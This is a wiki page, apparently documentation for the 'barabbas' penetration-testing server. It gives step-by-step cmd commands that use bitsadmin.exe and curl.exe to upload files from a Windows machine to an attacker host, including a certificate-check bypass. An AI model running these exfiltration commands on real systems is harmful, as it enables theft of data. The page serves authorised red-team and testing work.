# File Upload ➔ Windows ➔ cmd

**OVERVIEW**:
| Name | HTTP | HTTPS | Self-Signed X.509 | Max file size |
| :--- | :---: | :---: | :---: | :--- |
| [`bitsadmin.exe`](https://github.com/lighthouseitsecurity/barabbas/wiki/UL_-_Win_-_cmd#bitsadminexe-http-https) | :heavy_check_mark: | :heavy_check_mark: | :heavy_check_mark: | **200 MB** |
| [`curl.exe`](https://github.com/lighthouseitsecurity/barabbas/wiki/UL_-_Win_-_cmd#curlexe-http-https) | :heavy_check_mark: | :heavy_check_mark: | :heavy_check_mark: | **200 MB** |

**(identify supported options - Windows - file upload - cmd)**

```
@ECHO OFF & ECHO [*] cmd - file upload - available options & FOR %i IN (bitsadmin.exe curl.exe) DO @ECHO OFF & ECHO    [*] %i & dir /s /b C:\*%i & ECHO. & @ECHO ON
```

## `bitsadmin.exe` (HTTP; HTTPS)

[https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/bitsadmin](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/bitsadmin)

TESTED ON: Windows 10 (22H2); Windows Server 2022 (21H2)

**NOTES**:
  * uses `BITS_POST` (HTTP request method) for file upload
    * check barabbas source code for more information
  * may get stuck (BITSadmin client not starting upload)
    * restart web server (barabbas)
  * when uploading via HTTPS, copy target file to (current) user directory
    * may result with an error, otherwise

### (HTTP/HTTPS)

**1. [CLIENT] open cmd session**

*(open command prompt)*

**2. [CLIENT] specify file transfer parameters**

```
set ATT_HOST=192.168.5.11
set ATT_PORT=80
set ATT_PATH=/
set LFILE=testfile_200MB
set BITS_JOB=test
```

**NOTE**: copy target file to current directory

**3. [CLIENT] upload file**

```
bitsadmin.exe /transfer %BITS_JOB% /upload /priority FOREGROUND http://%ATT_HOST%/%LFILE% %CD%\%LFILE%
certutil.exe -hashfile %CD%\%LFILE% MD5
```

**NOTE**: if using HTTPS, replace `http` with `https`

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/ul/cmd/barabbas_-_client_-_win_-_ul_-_cmd_-_bitsadmin_-_1-3.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/ul/cmd/barabbas_-_client_-_win_-_ul_-_cmd_-_bitsadmin_-_2-3.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/ul/cmd/barabbas_-_client_-_win_-_ul_-_cmd_-_bitsadmin_-_3-3.jpg">
  </kbd>
</p>

### (HTTPS with self-signed X.509 certificate)

**1. [CLIENT] open cmd session**

*(open command prompt)*

**2. [CLIENT] specify file transfer parameters**

```
set ATT_HOST=192.168.5.11
set ATT_PORT=80
set ATT_PATH=/
set LFILE=testfile_200MB
set BITS_JOB=test
```

**NOTE**: copy target file to current directory

**3. [CLIENT] upload file**

```
bitsadmin.exe /create /upload %BITS_JOB%
bitsadmin.exe /setpriority %BITS_JOB% FOREGROUND
bitsadmin.exe /SetSecurityFlags %BITS_JOB% 30
bitsadmin.exe /addfile %BITS_JOB% https://%ATT_HOST%/%LFILE% %CD%\%LFILE%
bitsadmin.exe /resume %BITS_JOB%
bitsadmin.exe /info %BITS_JOB%
bitsadmin.exe /cancel %BITS_JOB%
certutil.exe -hashfile %CD%\%LFILE% MD5
```

## `curl.exe` (HTTP; HTTPS)

[https://ss64.com/nt/curl.html](https://ss64.com/nt/curl.html)

TESTED ON: Windows 10 (22H2); Windows Server 2022 (21H2)

**NOTES**:
  * supports file upload via HTTP request methods:
    * `POST`
    * `PUT`
  * HTTPS working with self-signed X.509 certificate
    * install certificate in certificate store, under *Current User ➔ Trusted Root Certification Authorities*
    * its `Common Name` field must contain, either:
      * DNS resolvable hostname
      * IP address of web server

### (`HTTP PUT` - HTTP/HTTPS)

**1. [CLIENT] open cmd session**

*(open command prompt)*

**2. [CLIENT] specify file transfer parameters**

```
set ATT_HOST=192.168.5.11
set ATT_PORT=80
set ATT_PATH=/
set LFILE=testfile_200MB
```

**NOTE**: copy target file to current directory

**3. [CLIENT] upload file**

```
curl -T %CD%\%LFILE% http://%ATT_HOST%/%LFILE%
certutil.exe -hashfile %CD%\%LFILE% MD5
```

**NOTE**: if using HTTPS, replace `http` with `https`

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/ul/cmd/barabbas_-_client_-_win_-_ul_-_cmd_-_curl_-_put_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/ul/cmd/barabbas_-_client_-_win_-_ul_-_cmd_-_curl_-_put_-_2-2.jpg">
  </kbd>
</p>

### (`HTTP POST` - HTTP/HTTPS)

**1. [CLIENT] open cmd session**

*(open command prompt)*

**2. [CLIENT] specify file transfer parameters**

```
set ATT_HOST=192.168.5.11
set ATT_PORT=80
set ATT_PATH=/
set LFILE=testfile_200MB
```

**NOTE**: copy target file to current directory

**3. [CLIENT] upload file**

```
curl.exe -F file=@%CD%\%LFILE% http://%ATT_HOST%/
certutil.exe -hashfile %CD%\%LFILE% MD5
```

**NOTE**: if using HTTPS, replace `http` with `https`


<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/ul/cmd/barabbas_-_client_-_win_-_ul_-_cmd_-_curl_-_post_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/ul/cmd/barabbas_-_client_-_win_-_ul_-_cmd_-_curl_-_post_-_2-2.jpg">
  </kbd>
</p>